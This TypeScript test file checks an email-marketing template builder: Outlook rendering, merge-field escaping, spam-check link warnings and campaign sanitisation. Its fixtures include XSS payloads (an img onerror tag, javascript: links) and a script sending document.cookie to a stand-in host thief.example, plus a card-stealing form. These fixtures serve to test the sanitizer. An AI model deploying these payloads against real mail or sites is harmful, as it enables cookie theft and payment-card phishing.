// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { Harness } from '../src/index.ts';
import { outlookColumnWidths, outlookView, tagBalance, wordsOf } from './attack-email-canvas.ts';
import { broken } from './attack-email-render.ts';
import { OWNER, SAM, bootMarketing, campaign, ok, readers, rest, sendNow, sender, word, type OutboundEmail, type Readers } from './attack-email-marketing.ts';

type Block = { type: string; props?: Record<string, unknown>; children?: Block[] };
let h: Harness;
const LONG = 10 * 60_000;
const asSam = () => rest(h, SAM);

async function template(name: string, document: Block[], subject = 'News from the Old Mill'): Promise<string> {
  return ok<{ id: string }>(await asSam().call('email-templates.create', { name: `${name} ${word()}`, subject, document }), `the template ${name}`).id;
}
async function rendered(name: string, document: Block[], values?: Record<string, string>) {
  const id = await template(name, document);
  const out = ok<{ html: string; text: string }>(await asSam().call('email-templates.render', { id, ...(values ? { values } : {}) }), `rendering ${name}`);
  return { id, ...out };
}
const balanced = (html: string) => Object.values(tagBalance(html)).every(([a, b]) => a === b);
const words = (text: string): Block => ({ type: 'text', props: { text } });

const NEW_BLOCKS: Record<string, Block> = {
  logo: { type: 'logo', props: { src: 'https://oldmill.example/images/logo.png', alt: 'Old Mill Kitchen logo', href: 'https://oldmill.example' } },
  'video-link': { type: 'video-link', props: { href: 'https://video.example/watch/cider-press', src: 'https://oldmill.example/images/press.jpg', alt: 'Pressing the first apples', label: 'Watch the cider press' } },
  products: {
    type: 'products',
    props: {
      columns: '3',
      button: 'Order now',
      items: [
        { name: 'Pressed apple juice', description: 'From our own orchard.', price: '$6.00', src: 'https://oldmill.example/images/juice.jpg', href: 'https://oldmill.example/shop/juice' },
        { name: 'Pear and ginger chutney', description: 'Small batch, made in house.', price: '$8.50', src: 'https://oldmill.example/images/chutney.jpg', href: 'https://oldmill.example/shop/chutney' },
        { name: 'Sourdough loaf', description: 'Baked every morning.', price: '$5.00', src: 'https://oldmill.example/images/loaf.jpg', href: 'https://oldmill.example/shop/loaf' },
      ],
    },
  },
  review: { type: 'review', props: { text: 'How was your supper at the mill?', button: 'Leave us a review', href: 'https://oldmill.example/review', stars: true } },
  faq: { type: 'faq', props: { items: [{ question: 'Is there parking?', answer: 'Yes, free after six behind the mill.' }, { question: 'Do you take walk-ins?', answer: 'On weeknights, when a table is free.' }] } },
};
const SHOWS: Record<string, string> = {
  logo: 'Old Mill Kitchen logo',
  'video-link': 'Watch the cider press',
  products: 'Pear and ginger chutney',
  review: 'How was your supper at the mill?',
  faq: 'Is there parking?',
};
const kept = (b: Block, show: 'phone' | 'desktop'): Block => ({ ...b, props: { ...b.props, show } });

beforeAll(async () => {
  h = await bootMarketing();
  await sender(h);
}, LONG);
afterAll(async () => {
  await h?.close();
});

describe('the new blocks kept to one kind of screen, in classic Outlook', () => {
  const seen = { made: 0, phoneShown: {} as Record<string, boolean>, phoneWhole: {} as Record<string, boolean>, desktopShown: {} as Record<string, boolean>, broken: {} as Record<string, string[]> };
  beforeAll(async () => {
    for (const [type, block] of Object.entries(NEW_BLOCKS)) {
      const shows = (html: string) => (type === 'logo' ? /<img[^>]*alt="Old Mill Kitchen logo"/.test(outlookView(html)) : wordsOf(outlookView(html)).includes(SHOWS[type] ?? ''));
      const where = {
        top: (b: Block) => [words('Supper at the mill.'), b, words('See you soon.')],
        section: (b: Block) => [{ type: 'section', props: {}, children: [words('Supper at the mill.'), b] }, words('See you soon.')],
        column: (b: Block) => [{ type: 'section', props: {}, children: [{ type: 'columns', props: {}, children: [{ type: 'column', props: {}, children: [b] }, { type: 'column', props: {}, children: [words('Supper at the mill.')] }] }] }, words('See you soon.')],
      };
      for (const [at, place] of Object.entries(where)) {
        const phone = await rendered(`${type} phone ${at}`, place(kept(block, 'phone')));
        const desk = await rendered(`${type} desktop ${at}`, place(kept(block, 'desktop')));
        seen.made += 2;
        seen.phoneShown[`${type} ${at}`] = shows(phone.html);
        seen.phoneWhole[`${type} ${at}`] = balanced(outlookView(phone.html)) && wordsOf(outlookView(phone.html)).includes('See you soon.');
        seen.desktopShown[`${type} ${at}`] = shows(desk.html);
        const rules = [...broken(phone.html, phone.text), ...broken(desk.html, desk.text)];
        if (rules.length > 0) seen.broken[`${type} ${at}`] = [...new Set(rules)];
      }
    }
  }, LONG);
  const none = (o: Record<string, boolean>) => Object.entries(o).filter(([, v]) => v).map(([k]) => k);
  const not = (o: Record<string, boolean>) => Object.entries(o).filter(([, v]) => !v).map(([k]) => k);

  it('regression: the scene: each new block rendered kept to phones and to desktops, at the top, in a section and in a column', () => {
    expect(seen.made).toBe(Object.keys(NEW_BLOCKS).length * 6);
  });
  it('regression: classic Outlook reads nothing of a new block kept to phones, and the rest of its email whole', () => {
    expect({ shown: none(seen.phoneShown), broken: not(seen.phoneWhole) }).toEqual({ shown: [], broken: [] });
  });
  it('regression: classic Outlook shows each new block kept to desktops', () => {
    expect(not(seen.desktopShown)).toEqual([]);
  });
  it('regression: none breaks a rule of classic Outlook, Gmail or Apple Mail', () => {
    expect(seen.broken).toEqual({});
  });
});

describe('the new blocks: rows, merge values and links', () => {
  const HOSTILE = '<img src=x onerror=alert(1)> **Prize** [claim it](https://prize.example/claim)';
  const seen = {
    widths: [] as number[][],
    inert: {} as Record<string, boolean>,
    mergedLink: { buttons: 0, javascript: false },
    schemeless: [] as string[],
    logo: { img: false, text: '' },
    picked: { button: false, words: false },
  };
  beforeAll(async () => {
    const three = await rendered('Three products a row', [NEW_BLOCKS['products'] as Block]);
    seen.widths = outlookColumnWidths(three.html);
    const faq = await rendered('Questions for a guest', [{ type: 'faq', props: { items: [{ question: 'Is {{contact.first_name|there}} coming?', answer: 'We saved {{contact.first_name|you}} a seat.' }] } }], { 'contact.first_name': HOSTILE });
    const product = await rendered('A product for a guest', [{ type: 'products', props: { columns: '1', items: [{ name: 'A gift for {{contact.first_name|you}}', description: 'Chosen for {{contact.first_name|you}}.', price: '$5.00' }] } }], { 'contact.first_name': HOSTILE });
    for (const [name, out] of Object.entries({ faq, product })) seen.inert[name] = !/<img[^>]*onerror|<strong>Prize|href="https:\/\/prize\.example/.test(out.html);
    const linked = await rendered('A product linked by a value', [{ type: 'products', props: { columns: '1', items: [{ name: 'Gift card', price: '$25.00', href: '{{contact.website|https://oldmill.example/gift}}' }] } }], { 'contact.website': 'javascript:alert(document.domain)' });
    seen.mergedLink = { buttons: (linked.html.match(/<a\b[^>]*href=/g) ?? []).length, javascript: /javascript:/i.test(linked.html) };
    const bare = await template('Links without a scheme', [
      { type: 'logo', props: { src: 'https://oldmill.example/images/logo.png', alt: 'Old Mill Kitchen', href: 'oldmill.example' } },
      { type: 'video-link', props: { href: 'video.example/watch/press', src: 'https://oldmill.example/images/press.jpg' } },
      { type: 'review', props: { href: 'oldmill.example/review' } },
      { type: 'products', props: { items: [{ name: 'Juice', href: 'oldmill.example/shop/juice' }] } },
    ]);
    const check = ok<{ warnings: { code: string; message: string }[] }>(await asSam().call('email.spam-check', { templateId: bare }), 'the spam check');
    seen.schemeless = ['oldmill.example', 'video.example/watch/press', 'oldmill.example/review', 'oldmill.example/shop/juice'].filter((l) => check.warnings.some((w) => w.code === 'broken-link' && w.message.includes(l)));
    const logo = await rendered('Logo of the Brand', [{ type: 'logo', props: { alt: 'Old Mill Kitchen' } }, words('Supper at the mill.')]);
    seen.logo = { img: /<img[^>]*alt="Old Mill Kitchen"/.test(logo.html), text: logo.text };
    const picked = await rendered('A picked product', [{ type: 'products', props: { columns: '1', items: [{ name: 'Sourdough loaf', description: 'Baked every morning.', price: '$5.00' }] } }]);
    seen.picked = { button: /<a\b[^>]*href=/.test(picked.html), words: wordsOf(picked.html).includes('Sourdough loaf') };
  }, LONG);

  it('regression: the scene: a product picked from the catalogue shows its words', () => {
    expect(seen.picked.words).toBe(true);
  });
  it('regression: a merge value never becomes markup, a mark or a link in questions, answers or a product, and a script link a value fills never goes', () => {
    expect({ inert: seen.inert, mergedLink: seen.mergedLink }).toEqual({ inert: { faq: true, product: true }, mergedLink: { buttons: 0, javascript: false } });
  });
  it('regression: a logo, video, review link or product linked without https:// is named by the spam check', () => {
    expect(seen.schemeless).toEqual(['oldmill.example', 'video.example/watch/press', 'oldmill.example/review', 'oldmill.example/shop/juice']);
  });
  it('regression: three products a row take three columns side by side in classic Outlook', () => {
    expect(seen.widths.map((r) => r.length)).toEqual([3]);
  });
  it('regression: a product put in from the catalogue goes with no button', () => {
    expect(seen.picked.button).toBe(false);
  });
  it('regression: a logo that draws nothing writes nothing in the plain-text part either', () => {
    expect({ img: seen.logo.img, text: seen.logo.text.includes('[Old Mill Kitchen]') }).toEqual({ img: false, text: false });
  });
});

describe('the ready emails and their example.com links', () => {
  const seen = { made: [] as string[], named: {} as Record<string, boolean>, unknownFields: [] as string[] };
  beforeAll(async () => {
    const starters = ok<{ starters: { id: string; name: string; subject?: string; document: { body: Block[] } }[] }>(await asSam().call('builder.starters.list', { kind: 'email' }), 'listing the ready emails').starters;
    const ready = starters.filter((s) => JSON.stringify(s.document.body).includes('example.com/'));
    for (const s of ready) {
      const made = await asSam().call('email-templates.create', { name: `${s.name} ${word()}`, subject: s.subject ?? s.name, document: s.document.body });
      if (!made.ok) continue;
      seen.made.push(s.id);
      const id = (made.data as { id: string }).id;
      const check = ok<{ warnings: { code: string; message: string }[] }>(await asSam().call('email.spam-check', { templateId: id }), `the spam check of ${s.name}`);
      seen.named[s.id] = check.warnings.some((w) => /example\.com/.test(w.message));
      if (check.warnings.some((w) => /merge|field/i.test(w.code))) seen.unknownFields.push(s.id);
    }
  }, LONG);

  it('regression: the scene: each ready email with an example.com link became a template', () => {
    expect(seen.made.length).toBeGreaterThanOrEqual(7);
  });
  it('regression: no ready email warns of a merge field we do not know', () => {
    expect(seen.unknownFields).toEqual([]);
  });
  it('regression: the spam check warns of the example.com links each ready email leaves for the business to replace', () => {
    expect(Object.entries(seen.named).filter(([, named]) => !named).map(([id]) => id)).toEqual([]);
  });
});

describe('a template written as HTML code and one written as plain text, sent through a Campaign', () => {
  const CODE = [
    '<h1 style="margin:0 0 12px;font-size:24px">Cider pressing day</h1>',
    '<p style="font-size:16px" onclick="steal()" onmouseover="steal()">Hi {{contact.first_name|there}}, bring a basket of apples on Saturday.</p>',
    '<script>document.location="https://thief.example/?c="+document.cookie</script>',
    '<form action="https://thief.example/card" method="post"><input name="card" placeholder="Card number"><button>Pay</button></form>',
    '<iframe src="https://thief.example/frame"></iframe>',
    '<a href="javascript:alert(document.domain)">Claim your prize</a>',
    '<a href="https://oldmill.example/cider">See the day</a>',
    '<!--[if !mso]><!--><div style="display:none">',
  ].join('\n');
  const seen = {
    code: { sent: 0, dirty: [] as string[], words: false, footer: false, footerOutlook: false, oneClick: false, value: '' },
    plain: { sent: 0, html: false, text: false, unsubscribe: false },
  };
  const ofReader = (mails: OutboundEmail[], people: Readers) => mails.find((m) => m.to.includes(people.emails[0] ?? ''));
  beforeAll(async () => {
    const stamp = word();
    const tag = `${stamp}-code`;
    const email = `rosalind.okafor@${stamp}.example.com`;
    const made = ok<{ id: string }>(await rest(h, OWNER).call('contacts.create', { firstName: '<b onmouseover="steal()">Rosalind</b>', lastName: 'Okafor', email, tags: [tag] }), 'adding the reader');
    const reader: Readers = { ids: [made.id], emails: [email], tag, people: [{ id: made.id, firstName: 'Rosalind', email }] };
    const codeT = await template('Cider pressing day, in code', [{ type: 'html', props: { html: CODE, code: true } }], 'Cider pressing day');
    const c = await campaign(h, 'Cider pressing day', reader, { templateId: codeT });
    const { mails } = await sendNow(h, c, reader);
    const m = ofReader(mails, reader);
    seen.code.sent = mails.length;
    const html = m?.html ?? '';
    seen.code.dirty = [/<script/i, /<[^>]*\son[a-z]+\s*=/i, /<form|<input/i, /<iframe/i, /javascript:/i, /thief\.example/i].filter((r) => r.test(html)).map(String);
    seen.code.words = html.includes('bring a basket of apples on Saturday');
    seen.code.footer = html.includes('/email/unsubscribe?token=') && (m?.text ?? '').includes('/email/unsubscribe?token=');
    seen.code.footerOutlook = outlookView(html).includes('/email/unsubscribe?token=');
    seen.code.oneClick = /\/email\/unsubscribe\?token=/.test(m?.headers?.['List-Unsubscribe'] ?? '');
    seen.code.value = /<b\b[^>]*>Rosalind/.test(html) ? 'markup' : html.includes('Rosalind') ? 'words' : 'missing';

    const plain = await readers(h, 1);
    const plainT = await template('Cider pressing day, plain', [{ type: 'text', props: { text: 'Hi {{contact.first_name|there}},\n\nBring a basket of apples on Saturday and we will press them for you.\n\nThe Old Mill', marks: true, plain: true } }], 'Cider pressing day');
    const p = await campaign(h, 'Cider pressing day, plain', plain, { templateId: plainT });
    const sent = await sendNow(h, p, plain);
    const pm = ofReader(sent.mails, plain);
    seen.plain = { sent: sent.mails.length, html: (pm?.html ?? '').trim() !== '', text: (pm?.text ?? '').includes('press them for you'), unsubscribe: (pm?.text ?? '').includes('/email/unsubscribe?token=') };
  }, LONG);

  it('regression: the scene: both Campaigns sent their one email', () => {
    expect([seen.code.sent, seen.plain.sent]).toEqual([1, 1]);
  });
  it('regression: HTML code goes out cleaned of scripts, handlers, forms, frames and script links, its words and the footer with its unsubscribe link kept, and the one-click header', () => {
    expect({ dirty: seen.code.dirty, words: seen.code.words, footer: seen.code.footer, footerOutlook: seen.code.footerOutlook, oneClick: seen.code.oneClick }).toEqual({ dirty: [], words: true, footer: true, footerOutlook: true, oneClick: true });
  });
  it('regression: a name that is markup reaches the reader of HTML code as words', () => {
    expect(seen.code.value).toBe('words');
  });
  it('regression: a plain-text template sends its words and the unsubscribe line in the text part', () => {
    expect([seen.plain.text, seen.plain.unsubscribe]).toEqual([true, true]);
  });
  it('regression: a plain-text template goes as a text part alone, with no HTML part', () => {
    expect(seen.plain.html).toBe(false);
  });
});

describe("a snippet and a trigger link put in by the words' bar, sent through a Campaign", () => {
  interface Link {
    id: string;
    name: string;
    shortUrl: string;
    status: string;
  }
  const BROWSER = { 'user-agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/605.1.15' };
  const seen = { listed: [false, false], greetings: [] as boolean[], personal: [] as number[], differ: false, inText: [] as number[], named: [] as (string | null)[], ids: [] as string[] };
  beforeAll(async () => {
    const snippetName = `Supper greeting ${word()}`;
    ok(await rest(h, OWNER).call('conversations.snippets.create', { name: snippetName, body: 'Hi {{contact.first_name|there}}, we kept a table by the fire for you.' }), 'the snippet');
    const snippets = ok<{ snippets: { name: string; body: string }[] }>(await asSam().call('conversations.snippets.list', { query: snippetName }), 'searching snippets').snippets;
    const snippet = snippets.find((s) => s.name === snippetName);
    const made = ok<{ link: Link | null }>(await asSam().call('links.create', { name: 'Harvest supper [Friday]', kind: 'trigger', destination: { url: 'https://oldmill.example/book-a-table' } }), 'the trigger link').link;
    const links = ok<{ links: Link[] }>(await asSam().call('links.list', { kind: 'trigger', limit: 200 }), 'listing trigger links').links;
    const link = links.find((l) => l.id === made?.id);
    seen.listed = [snippet !== undefined, link?.status === 'active'];
    if (!snippet || !link) return;
    const text = `${snippet.body}\n\nBook your seat: [${link.name}](${link.shortUrl})`;
    const t = await template('Harvest supper by the fire', [{ type: 'text', props: { text, marks: true } }], 'A table by the fire');
    const two = await readers(h, 2);
    const c = await campaign(h, 'Harvest supper by the fire', two, { templateId: t });
    const { mails } = await sendNow(h, c, two);
    const escaped = link.shortUrl.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    const personalIn = (s: string | undefined) => [...new Set((s ?? '').match(new RegExp(`${escaped}/[A-Za-z0-9_.~-]+`, 'g')) ?? [])];
    const ofReader = two.people.map((p) => mails.find((m) => m.to.includes(p.email)));
    seen.greetings = two.people.map((p, i) => wordsOf(ofReader[i]?.html ?? '').includes(`Hi ${p.firstName}, we kept a table by the fire for you.`));
    seen.personal = ofReader.map((m) => personalIn(m?.html).length);
    seen.inText = ofReader.map((m) => personalIn(m?.text).length);
    const first = ofReader.map((m) => personalIn(m?.html)[0]);
    seen.differ = first[0] !== undefined && first[1] !== undefined && first[0] !== first[1];
    for (const address of first) if (address) await h.fetch(address, { method: 'GET', headers: BROWSER });
    await h.engine?.settle();
    seen.named = (await h.pools.migrator.query<{ contact_id: string | null }>('SELECT contact_id FROM link_hits WHERE link_id = $1', [link.id])).rows.map((r) => r.contact_id).sort();
    seen.ids = [...two.ids].sort();
  }, LONG);

  it('regression: the scene: the snippet and the trigger link are listed as the pickers ask for them', () => {
    expect(seen.listed).toEqual([true, true]);
  });
  it("regression: the snippet's merge field is filled for each reader", () => {
    expect(seen.greetings).toEqual([true, true]);
  });
  it('regression: the trigger link is each reader’s own, in the HTML and the text part, and each click names its reader', () => {
    expect({ personal: seen.personal, inText: seen.inText, differ: seen.differ, named: seen.named }).toEqual({ personal: [1, 1], inText: [1, 1], differ: true, named: seen.ids });
  });
});
